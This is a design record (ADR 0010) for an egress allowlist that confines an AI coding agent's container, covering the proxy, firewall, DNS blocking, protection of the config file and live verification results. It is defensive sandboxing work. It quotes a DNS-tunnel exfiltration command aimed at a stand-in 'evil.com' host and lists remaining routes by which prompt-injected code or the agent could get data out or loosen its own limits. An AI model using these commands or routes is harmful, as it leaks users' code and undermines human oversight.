# ADR 0010: Opt-in deny-by-default outbound egress allowlist

- Date: 2026-12-21
- Status: Accepted

## Context

Even with host-held GitHub credentials (Increment 4a), host-held LLM
credentials (Increment 4b, [ADR 0009](0009-host-llm-credential-broker.md)),
`--clone` workspaces (Increment 3), and `host_guard` blocking host/LAN/metadata
ranges (Increment 2), Pi's container still has unrestricted access to the public
internet. Prompt-injected code running inside the container can exfiltrate
workspace source code to any attacker-controlled host over HTTPS, raw TCP, or
DNS queries.

[ADR 0007](0007-isolation-strategy-and-alternatives.md) scoped Increment 5 as an
opt-in mode where Pi's container can reach only an allowlist of domains through
a host proxy and `iptables` blocks every other direct outbound connection.

Inspecting Pithos's existing brokers and container networking surfaced four
constraints that shaped the design:

1. **`llm_broker` already owns `HTTPS_PROXY` and blind-tunnels non-LLM traffic:**
   When the LLM broker is active, `HTTPS_PROXY` points to it and its
   blind-tunnel branch forwards any `:443` host that resolves to public IPs.
   Running a separate egress proxy without restricting `llm_broker`'s
   blind-tunnel branch would leave an immediate bypass.
2. **Docker Desktop resolves `host.docker.internal` via DNS, and user-defined
   networks DNAT `127.0.0.11:53` before `filter OUTPUT`:** Blocking all
   outbound DNS stops DNS exfiltration completely without needing a filtering
   DNS server, provided `host.docker.internal` is pinned in `/etc/hosts` via
   `--add-host host.docker.internal:host-gateway` on the `host_guard` holder
   and all ports/protocols to `127.0.0.11/32` are rejected before `-o lo`.
3. **`.pithos` lives inside the container-writable workspace:** Without
   write-protecting `.pithos`, injected code could append an attacker domain to
   `egress.allow` for the next run.
4. **Pi's `/login` re-auth flow runs inside the container:** With `llm_broker`
   active, Pi 1.10.0's OAuth `/login` modules contact `auth.openai.com`
   (`openai`, `openai-codex`) and `oauth2.googleapis.com` (`google-ai-ultra`)
   from inside the container.

## Decision

- **Opt-in `.pithos` schema (off by default):** When `egress:` is absent,
  behavior is unchanged. When present:
  ```yaml
  egress:
    defaults: true # optional, default: true
    allow:
      - "docs.rs"
      - "*.example.com"
  ```
  Patterns accept exact ASCII hostnames and strict subdomain wildcards
  (`*.domain.tld` with at least two suffix labels; never matches the bare
  domain) and reject schemes, paths, ports, IP literals, numeric TLDs, and
  duplicates. `defaults: true` adds `pi.dev`, `pypi.org`,
  `files.pythonhosted.org`, and package registries for declared `.pithos`
  toolchains (`crates.io`/`index.crates.io`/`static.crates.io`,
  `registry.npmjs.org` for `node` or `npm:` `pi.extensions`, `api.nuget.org`,
  `proxy.golang.org`/`sum.golang.org`). `storage.googleapis.com` (an optional
  Go module redirect) is intentionally omitted because it hosts arbitrary
  multi-tenant buckets.
- **Zero-DNS, deny-by-default `host_guard` (`OUTPUT DROP` + fast `REJECT`):**
  When `egress:` is set, the holder gets `--add-host
  host.docker.internal:host-gateway` (shared via `--network container:<holder>`),
  `host_guard` loads `:OUTPUT DROP` with catch-all TCP-reset + `REJECT` on IPv4
  and (when `/proc/net/if_inet6` exists) IPv6, rejects all traffic to
  `127.0.0.11/32` before `-o lo -j ACCEPT`, emits zero port-53 `ACCEPT` rules,
  allows link-local ICMPv6 Neighbor Discovery (types 133–136, RFC 4890), and
  proves at startup that discovered nameservers are unreachable, a non-local
  probe (`198.51.100.1:443`) rejects fast offline or online, and
  `host.docker.internal` still resolves from `/etc/hosts`.
- **Plain `:443` `CONNECT` proxy, single port with `llm_broker`:**
  - Reuses `https_broker::connect` (`read_connect`, `tunnel`, `is_public_ip`,
    `Slots`) with no TLS interception and no new CA. Port `443` only; plain HTTP
    is refused (`405`), `HTTP_PROXY` and `NODE_USE_ENV_PROXY` stay unset, and
    every resolved upstream IP must pass `is_public_ip`.
  - When `llm_broker` is active, it enforces the shared `EgressPolicy` on its
    blind-tunnel branch (one proxy port, zero bypass) and auto-allows only the
    configured providers' `/login` hosts (`auth.openai.com`,
    `oauth2.googleapis.com`). When `llm_broker` is off, a standalone egress
    proxy listens on `127.0.0.1:0`.
  - When `github_broker` is active, `github.com` and `api.github.com` are
    force-blocked on the egress path (even if matched by `egress.allow`), so
    `git` and `gh` remain the only path. Token-free download hosts
    (`codeload.github.com`, `objects.githubusercontent.com`) follow the normal
    allowlist.
  - Proxy env vars (`HTTPS_PROXY`, `https_proxy`, `NO_PROXY`, `no_proxy`) are
    passed via Docker's client environment (`-e NAME` only, never token values
    in argv) so `entrypoint.sh`, Pi, and `pithos run -- <cmd>` all inherit them.
  - `PITHOS_EGRESS_STATUS=ready` is set next to them, in both the standalone
    and the LLM-shared mode. It tells in-container tools that `HTTPS_PROXY` is
    the Pithos host proxy and not an arbitrary one. `@pithos-kit/web` gates its
    `web_fetch` proxy mode on it, so a corporate `HTTPS_PROXY` outside Pithos
    never replaces that tool's own resolve, vet and pin checks.
- **Tamper protection on `.pithos`:** Pithos reads the host `.pithos` before
  image build, `--clone` init, or container start, verifies it is a regular
  unlinked file (`O_NOFOLLOW`, `nlink == 1`), mounts it read-only at
  `<workspace>/.pithos` in both normal bind-mount and `--clone` runs, and prints
  custom `egress.allow` entries in the startup narration on every run.
- **Live denied log + exit summary:** Every denial (including tunnel-stage
  non-public IP refusals) appends a flushed UTC line to a private host-only
  file (`~/.pithos-run-files/run-.../egress-denied.log`, `0600`, capped at
  1 MiB), printed in the startup line and removed at exit; a bounded
  deduplicated summary prints to host stderr when the run finishes.
- **Refuse `--browser` with `egress:` in v1; fail closed on non-macOS:**
  Combining `--browser` (`headless` or `host`) with `egress:` exits with code
  `2` so the browser cannot bypass the allowlist. On non-macOS, runs with
  `egress:` configured fail closed instead of silently running unrestricted.

## Alternatives considered

- **Run a separate egress proxy alongside `llm_broker`:** Rejected because Pi
  and its `bash` tools read a single `HTTPS_PROXY`, and leaving `llm_broker`'s
  blind-tunnel branch unfiltered would bypass `egress.allow`.
- **Keep container DNS open (or run a host DNS proxy):** Rejected because open
  DNS enables trivial DNS-tunnel exfiltration (`dig <hex>.evil.com`), while
  `--add-host host.docker.internal:host-gateway` lets every `CONNECT` client
  work with zero container DNS.
- **Support `--browser` alongside `egress:` in v1:** Deferred; refusing the
  combination closes the bypass in ~5 lines until sidecar/host-browser egress
  wiring is scoped separately.
- **Decouple runtime-only `.pithos` keys from image fingerprinting now:**
  Deferred to keep v1 small. Editing `egress.allow` triggers a BuildKit
  cache-hit rebuild (measured at ~5 s total including launch on a
  toolchain-free project); stripping runtime-only keys (`egress`,
  `host_access`, `github`, `sessions`) before hashing is a small follow-up if
  rebuild latency becomes an issue.

## Threat-model limits (what this does NOT stop)

- **Exfiltration through allowed domains:** Any domain in `egress.allow` or
  `defaults`, brokered GitHub endpoints (`github.com` pushes on allowed
  branches, `gh` issues/PRs), LLM inference endpoints, and auto-allowed `/login`
  hosts can still carry outbound data.
- **Exfiltration via `web_search` queries:** When host web search is configured,
  queries run on the host and are not limited by `egress.allow`. Removing the
  web extension does not close this path: the host search broker still starts
  and its port and token stay in the container's environment. Run with
  `--pi --offline` or `PI_OFFLINE=1`, or remove the host search config, to
  disable it.
- **No TLS inspection on blind tunnels:** For non-brokered allowed hosts, the
  proxy checks only the `CONNECT` target (`host:443`); TLS SNI, URL paths, HTTP
  methods, and payloads inside the tunnel are not inspected.
- **Shared/multi-tenant hosts in `egress.allow`:** Adding hosts such as
  `storage.googleapis.com`, `*.amazonaws.com`, or `*.workers.dev` lets code
  reach any attacker endpoint hosted on that domain.
- **`.pithos` edits via Git:** Mounting `.pithos` read-only blocks direct
  writes/renames inside the container, but Pi can still commit a modified
  `.pithos` blob on a Git branch (or in a `--clone` export) that takes effect if
  the user later merges or checks it out on the host. Review `.pithos` diffs
  like code. Note also that `host_access.ports` and `github.push_branches`
  remain workspace-editable when `egress:` is off (fixing that outside egress
  mode is out of scope here).
- **Host services via `host_access.ports`:** Any host TCP port opened in
  `host_access.ports` stays reachable and is outside egress control if that
  service forwards traffic outward.
- **Image builds (`docker build`) and container kernel boundary:** Image builds
  run trusted `.pithos` recipes before Pi starts and are not egress-filtered.
  Runtime enforcement relies on container netns isolation plus `--cap-drop=ALL`
  and `no-new-privileges` (same boundary as ADR 0007).

## Verification status

**Verified live on macOS Docker Desktop (scratch projects, standalone proxy,
default bridge network, no LLM or GitHub broker):**

- Allowlist: allowed host `200`, wildcard match with the bare domain blocked,
  denied hosts `403`, raw IP and port `80` via the proxy `403`.
- Firewall: direct IP connect refused in ~6 ms, DNS lookup fails, direct UDP
  DNS to a public resolver blocked, `host.docker.internal` resolves, a host
  port that is not allowed is unreachable.
- `.pithos`: write, `rm` and `mv` fail (`EROFS`/`EBUSY`) in normal and
  `--clone` runs.
- Package managers through the proxy: `pip download`, `npm install`,
  `cargo fetch`, `dotnet new` / `dotnet add package` / `dotnet restore` (the
  `.NET` `407` Basic challenge-response retry works), and `go get` via
  `proxy.golang.org`. `.NET` telemetry to `dc.services.visualstudio.com` is
  blocked and `dotnet` carries on.
- `--clone` + `egress:` end to end (allowed `200`, denied `403`, direct connect
  refused).
- `git clone` from `github.com` without the GitHub broker: `403`.
- `web_fetch` from the `@pithos-kit/web` branch that reads
  `PITHOS_EGRESS_STATUS`: allowed host `200` in ~320 ms, denied host and raw IP
  refused with the proxy's `403`, plain `http://` refused.
- `--browser` + `egress:` exits `2`; the startup line and exit summary match;
  a rebuild after an `egress.allow` edit takes ~5 s in total (cache hits).

**Verified by the daemon-backed test only** (`tests/host_guard_docker.rs`,
`egress_restricted_blocks_dns_and_direct_outbound_on_bridge_and_custom_network`):
Docker's embedded DNS at `127.0.0.11` is blocked on a user-defined network. The
test fails when the earlier `--dport 53` rule is put back.

**Verified live with the LLM broker (one shared proxy port, `defaults: false`,
empty `allow`):** Anthropic model calls through the broker work, streaming
included, without `api.anthropic.com` in `egress.allow`. A host that is not
allowed (`example.com`) gets `403` and shows up in the exit summary. This ran on
the branch that adds Anthropic API keys to the broker.

**Verified live with the GitHub broker (invalid token, with and without the LLM
broker):** `git` and `gh` reach GitHub through the broker (GitHub itself answered
`401`). `github.com` and `api.github.com` get `403` on the egress path even with
`github.com` in `egress.allow`, and connecting directly fails.
`codeload.github.com` works when allowed; `objects.githubusercontent.com` is
blocked when not.

**Not verified live yet:**
- IPv6-enabled networks (ICMPv6 Neighbor Discovery rules types 133–136 are
  unit-tested only).
- LLM broker + egress for OpenAI and Google: inference calls, and the
  auto-allowed `/login` hosts `auth.openai.com` / `oauth2.googleapis.com`.
- GitHub broker + egress with a valid token: an authenticated fetch and push.
- `web_search` and the clipboard bridge under egress (expected to keep working
  from the code: both use host ports that `host_guard` allows).
- A released `@pithos-kit/web` with the `web_fetch` proxy mode (0.4.0 does not
  have it).

## Future work

- Support `--browser` (`headless` and `host`) with `egress:` enabled (sidecar
  `host_guard` + `browser/host/egress.rs` allowlist enforcement).
- Decouple runtime-only `.pithos` keys from image fingerprinting if rebuild
  latency on allowlist edits proves bothersome.
- Native Linux egress transport.
